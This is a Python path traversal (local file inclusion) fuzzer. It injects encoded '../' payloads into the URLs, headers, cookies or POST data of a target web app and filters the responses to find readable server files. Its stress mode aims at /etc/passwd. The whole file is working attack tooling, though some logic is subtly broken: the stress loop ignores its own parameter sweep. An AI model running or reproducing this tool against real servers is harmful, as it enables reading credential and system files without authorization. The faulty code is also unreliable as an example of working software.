#!/usr/bin/env python3
import argparse
import os
import random
import re
import requests
import string
import sys
import time

def string_hex(txt, ignore_chars=string.ascii_letters+string.digits, prefix="%"):
    hexstr = ""

    for c in txt:
        if c not in ignore_chars:
            hexstr += prefix + c.encode().hex()
        else:
            hexstr += c

    return hexstr

def random_string(n):
    return ''.join(random.choices(string.ascii_letters + string.digits, k=n))

def count_lines(txt):
    return len(txt.split('\n'))

def count_words(txt):
    return len(txt.split())

def random_traversal(n):
    path = ''
    for x in range(n):
        dot = '.' * random.randint(1,4)
        slash = '/' * random.randint(1,3)
        path += dot + slash
        if dot == '.': path += '../'
    return path + "/"

def generate_traversal(method, nb):
    list_prefix = ['../', '..//', '....//']
    
    if method > len(list_prefix):
        path = ''
        for x in range(nb):
            path += random.choice(list_prefix)
        return path
    else:
        return list_prefix[method] * nb

def replace_traversal(payload, method):
    list_prefix = ['/', '\\', '\\\\', '/./']
    return payload.replace('/', list_prefix[method])    

def build_payload(filename, args):

    if args.var:
        filename = filename.replace('[VAR]', args.var)

    if args.variant == 999:
        back_to_root = random_traversal(args.depth) 
    else:
        back_to_root = generate_traversal(args.variant, args.depth)

    back_to_root = replace_traversal(back_to_root, args.separator)
    payload = back_to_root + filename

    if args.prefix:
        payload = args.prefix + payload

    if args.encode == 1:
        payload = string_hex(payload, string.ascii_letters+string.digits+".")
    elif args.encode == 2:
        payload = string_hex(payload, string.ascii_letters+string.digits+".")
        payload = string_hex(payload, string.ascii_letters+string.digits+".")
    elif args.encode == 3:
        payload = string_hex(payload, string.ascii_letters+string.digits)
    elif args.encode == 4:
        payload = string_hex(payload, ignore_chars="")
    elif args.encode == 5:
        payload = string_hex(payload, ignore_chars="")
        payload = string_hex(payload, ignore_chars=string.ascii_letters+string.digits)

    if args.null:
        payload = payload + "%00"

    return payload

def do_query(args, payload):

    url, method, timeout, proxy = args.url, args.method, args.timeout, args.proxy

    if "LFI" in url:
        url = url.replace("LFI", payload)

    headers = parse_replace(args.headers, payload)
    cookies = parse_replace(args.cookies, payload)
    data = parse_replace(args.data, payload)

    start_time = time.time()

    if method == "GET":
        response = requests.get(url, headers=headers, cookies=cookies, timeout=timeout, proxies=proxy)
    
    elif method == "POST":
        if "Content-Type" not in headers:
            headers["Content-Type"] = "application/x-www-form-urlencoded"

        response = requests.post(url, data=data, headers=headers, cookies=cookies, timeout=timeout, proxies=proxy)

    duration = round((time.time() - start_time) * 1000, 3)

    status_code = response.status_code
    lines = count_lines(response.text)
    words = count_words(response.text)
    size = len(response.text)
    text = response.text

    return status_code, lines, words, size, text, duration

def parse_range_arg(txt):
    if not txt:
        return []

    result = []
    for token in map(str.strip, txt.split(",")):
        if re.fullmatch(r"\d+", token):
            result.append(int(token))

        elif re.fullmatch(r"\d+\s*-\s*\d+", token):
            start, end = map(int, re.split(r"\s*-\s*", token))
            if start > end:
                continue
            result.extend(list(range(start, end+1)))

    return result


def parse_multiple_args(arg):
    data = {}
    for a in arg or []:
        if "=" in a:
            key, value = a.split('=', 1)
            data[key] = value
        else:
            data[a] = ""

    return data


def compare_duration(x, condition):
    if len(condition) < 2:
        return None

    if condition[0] not in ["<", ">"]:
        return None

    try:
        y = int(condition[1:])
    except Exception as e:
        return None

    if condition[0] == "<":
        return x < y
    else:
        return x > y


def parse_replace(data, payload):
    if data:
        for key in data:
            if "LFI" in data[key]:
                data[key] = data[key].replace("LFI", payload)

        return data
    return {}



def result_filtered(args, status_code, lines, words, size, text, duration):
    
    checks = []

    if args.fc:
        checks.append(status_code in args.fc)

    if args.fl:
        checks.append(lines in args.fl)

    if args.fw:
        checks.append(words in args.fw)

    if args.fr:
        checks.append(args.fr in text)

    if args.fs:
        checks.append(size in args.fs)

    if args.ft:
        ret = compare_duration(duration, args.ft)
        if ret is not None:
            checks.append(ret)

    if len(checks) == 0:
        return False

    if args.fmode == "or":
        return True in checks
    else:
        return False not in checks

def result_match(args, status_code, lines, words, size, text, duration):
    
    checks = []

    if args.mc:
        checks.append(status_code in args.mc)

    if args.ml:
        checks.append(lines == args.ml)

    if args.mw:
        checks.append(words == args.mw)

    if args.mr:
        checks.append(args.mr in text)

    if args.ms:
        checks.append(size == args.ms)

    if args.mt:
        ret = compare_duration(duration, args.mt)
        if ret is not None:
            checks.append(ret)

    if len(checks) == 0:
        return False

    if args.mmode == "or":
        return True in checks
    else:
        return False not in checks

def write_file(directory, filename, txt):

    filename = filename.replace('/', '_')
    with open(directory + "/" + filename, 'w') as f:
        f.write(txt)


def stress(args, filename):

    parameters = {}

    for depth in [0,5,10]:
        for encode in [0,1,2]:
            for sep in [0,1,2,3]:
                for variant in [0,1,2,999]:
                    for prefix in ['', random_string(8), '/var/www/html/']:
                        for append_null in [True, False]:

                            payload = build_payload(filename, args)
                            
                            status_code, lines, words, size, text, duration = do_query(args, payload)

                            if not result_filtered(args, status_code, lines, words, size, text, duration) and \
                                    result_match(args, status_code, lines, words, size, text, duration):
                                
                                if not parameters:
                                    parameters = {"depth": depth, "encode": encode, "sep": sep, "variant": variant, "prefix": prefix, "null": append_null}
                                print(f'{filename}\t\t[Status: {status_code}, Size: {size}, Words: {words}, Lines: {lines}, Duration: {duration}ms')
    if parameters:
        print("Found working parameters: ")
        print(parameters)




def msg_usage(name=None):
    return f'''
    {name} -u http://site.com/?page= -w lfi_list.txt
'''

def print_args(args):
    
    print("_" * 50)
    print(f"""
 :: Method           : {args.method}
 :: URL              : {args.url}
 :: Wordlist         : LFI: {args.wordlist}
 :: Timeout          : {args.timeout}
""", end="")

    if args.headers:
        print(f" :: Headers          : {args.headers}")
    if args.cookies:
        print(f" :: Cookies          : {args.cookies}")
    if args.data:
        print(f" :: Data             : {args.data}")
    if args.var:
        print(f" :: Var              : {args.var}")
    if args.proxy:
        print(f" :: Proxy            : {args.proxy}")

    if args.mc:
        print(f" :: Matcher          : Response status: {args.mc}")
    if args.ml:
        print(f" :: Matcher          : Response lines: {args.ml}")
    if args.mr:
        print(f" :: Matcher          : Response regex: {args.mr}")
    if args.ms:
        print(f" :: Matcher          : Response size: {args.ms}")
    if args.mt:
        print(f" :: Matcher          : Response time: {args.mt}")
    if args.mw:
        print(f" :: Matcher          : Response words: {args.mw}")

    if args.fc:
        print(f" :: Filter           : Response status: {args.fc}")
    if args.fl:
        print(f" :: Filter           : Response lines: {args.fl}")
    if args.fr:
        print(f" :: Filter           : Response regex: {args.fr}")
    if args.fs:
        print(f" :: Filter           : Response size: {args.fs}")
    if args.ft:
        print(f" :: Filter           : Response time: {args.ft}")
    if args.fw:
        print(f" :: Filter           : Response words: {args.fw}")

    print("_" * 50)
    print()


def is_keyword_set(args, keyword="LFI"):

    if keyword in args.url:
        return True

    if args.headers and True in [True for header in args.headers if keyword in header]:
        return True

    if args.cookies and True in [True for cookie in args.cookies if keyword in cookie]:
        return True

    if args.data and True in [True for d in args.data if keyword in d]:
        return True

    return False


def print_query(args, payload):

    url, method, proxy = args.url, args.method, args.proxy

    if "LFI" in url:
        url = url.replace("LFI", payload)

    headers = parse_replace(args.headers, payload)
    cookies = parse_replace(args.cookies, payload)
    data = parse_replace(args.data, payload)

    session = requests.Session()

    request = requests.Request(
        method,
        url,
        headers=headers,
        cookies=cookies,
        data=data,
        )

    prepared = session.prepare_request(request)

    print(prepared.method, prepared.url)
    
    for key in prepared.headers:
        print(f"{key}: {prepared.headers[key]}")
    print(f"POST body: {prepared.body}")
    print()

def main():

    parser = argparse.ArgumentParser(description='LFI Fuzzer') #, usage=msg_usage('%(prog)s'))

    group0 = parser.add_argument_group('Required parameters')
    group0.add_argument('-u', '--url', required=True, help='URL to fuzz')
    group0.add_argument('-w', '--wordlist', required=True)

    group1 = parser.add_argument_group('HTTP options')
    group1.add_argument('-H', '--headers', metavar="KEY=VALUE", type=str, action="append", help='NAME=VALUE. Multiple -H flags are accepted.')
    group1.add_argument('-X', '--method', type=str, default="GET", choices=["GET","POST"], help='HTTP method to use')
    group1.add_argument('-b', '--cookies', metavar="KEY=VALUE", type=str, action="append", help='NAME=VALUE. Multiple -b flags are accepted.')
    group1.add_argument('-d', '--data', metavar="KEY=VALUE", type=str, action="append", help='POST data')
    group1.add_argument('-t', '--timeout', type=int, default=10, help='HTTP request timeout in seconds. (default: 10)')
    group1.add_argument('-x', '--proxy', type=str, help='Proxy URL (SOCKS5 or HTTP). For example: http://127.0.0.1:8080 or socks5://127.0.0.1:8080')

    group2 = parser.add_argument_group('Fuzz parameters')
    group2.add_argument('-D', '--depth', type=int, default=10, help='Number of times going up in directory tree')
    group2.add_argument('-e', '--encode', type=int, default=0, choices=[0,1,2,3,4,5], help="0: no encoding, 1: encode all but alphanum and dot, 2: double encode all but alphanum and dot, 3: encode all but alphanum, 4: encode all, 5: double encode all")
    group2.add_argument('-p', '--prefix', default='', help='Real of a fake path to prefix to payload')
    group2.add_argument('-n', '--null', action='store_true', help='Add a null char at the URL end')
    group2.add_argument('-v', '--variant', type=int, default=0, choices=[0,1,2,999], help='Traversal method : 0=../ 1=..// 2=....// 999=random')
    group2.add_argument('-s', '--separator', type=int, default=0, choices=[0,1,2,3], help='Dir separator : 0=/ 1=\\ 2=\\\\ 3=/./')
    group2.add_argument('--var', default='', help='Replace [VAR] placeholder with this value')

    group3 = parser.add_argument_group('Behaviours')
    group3.add_argument('-S', '--stress', action='store_true', help='Try every parameters with every item of wordlist')
    group3.add_argument('-o', '--print', action='store_true', help="Don't fuzz, only output URLs to STDOUT")
    group3.add_argument('-od', help='Directory path to store matched results to')
    group3.add_argument('--debug', action='store_true', help='Debug')

    group4 = parser.add_argument_group('Matcher options')
    group4.add_argument('-mc', type=str, help='Match HTTP status codes, or "all" for everything. (default: 200-299,301,302,307,401,403,405,500)')
    group4.add_argument('-ml', type=int, help='Match amount of lines in response')
    group4.add_argument('-mmode', default="or", type=str, choices=['or','and'], help='Matcher set operator. Either of: and, or (default: or)')
    group4.add_argument('-mr', type=str, help='Match regexp')
    group4.add_argument('-ms', type=int, help='Match HTTP response size')
    group4.add_argument('-mt', type=str, help='Match how many milliseconds to the first response byte, either greater or less than. EG: >100 or <100')
    group4.add_argument('-mw', type=int, help='Match amount of words in response')

    group5 = parser.add_argument_group('Filter options')
    group5.add_argument('-fc', type=str, help='Filter HTTP status codes from response. Comma separated list of codes and ranges')
    group5.add_argument('-ft', type=str, help='Filter by amount of lines in response. Comma separated list of line counts and ranges')
    group5.add_argument('-fl', type=str, help='Filter by amount of lines in response. Comma separated list of line counts and ranges')
    group5.add_argument('-fs', type=str, help='Filter HTTP response size. Comma separated list of sizes and ranges')
    group5.add_argument('-fr', type=str, help='Filter regexp')
    group5.add_argument('-fmode', default="or", type=str, choices=['or','and'], help='Filter set operator. Either of: and, or (default: or)')
    group5.add_argument('-fw', type=str, help='Filter by amount of words in response. Comma separated list of word counts and ranges')
    
    args, letftovers = parser.parse_known_args()

    if args.wordlist and not os.path.isfile(args.wordlist):
        print(f"[-] {args.wordlist} not found")
        exit()

    if args.od and not os.path.isdir(args.od):
        print(f"[-] {args.od} not found")
        exit()

    if not is_keyword_set(args):
        print(f"[-] Keyword LFI not found in URL, headers, cookies or POST data")
        exit()

    if not args.mc and not args.ml and not args.mr and not args.ms and not args.mt and not args.mw:
        args.mc = "200-299,301,302,307,401,403,405,500"

    print_args(args)

    args.mc = parse_range_arg(args.mc)
    args.fc = parse_range_arg(args.fc)
    args.fl = parse_range_arg(args.fl)
    args.fs = parse_range_arg(args.fs)
    args.fw = parse_range_arg(args.fw)

    args.headers = parse_multiple_args(args.headers)
    args.cookies = parse_multiple_args(args.cookies)
    args.data = parse_multiple_args(args.data)

    if args.data and args.method not in ["POST"]:
        print(f"[-] Can't send POST data with method {args.method}")
        exit()

    if args.prefix and args.prefix[-1] != "/":
        print(f"[?] Warning: prefix doesn't end with /, it may not fit as a directory")
        exit()

    if args.proxy:
        idx = args.proxy.find(':')
        if idx:
            scheme = args.proxy[0:idx]
            args.proxy = {scheme: args.proxy}
        else:
            args.proxy = {'http': args.proxy}

    if args.stress:
        stress(args, "/etc/passwd")
        exit()

    with open(args.wordlist, 'r') as f:

        for line in f:

            line = output_line = line.strip()

            if not line or line[0] == "#":
                continue

            if "[VAR]" in line and not args.var:
                continue

            line = output_line = line.replace("[VAR]", args.var)

            if args.depth > 0 and line[0] == "/":
                line = line[1:]

            payload = build_payload(line, args)

            status_code, lines, words, size, text, duration = do_query(args, payload)

            if not result_filtered(args, status_code, lines, words, size, text, duration) and \
                    result_match(args, status_code, lines, words, size, text, duration):

                if args.debug:
                    print_query(args, payload)

                print(f'{output_line[-30:]:<30} [Status: {status_code}, Size: {size}, Words: {words}, Lines: {lines}, Duration: {duration}ms]')
                
                if args.od:
                    write_file(args.od, output_line, text)


if __name__ == "__main__":
    main()
    print(f" :: Done")
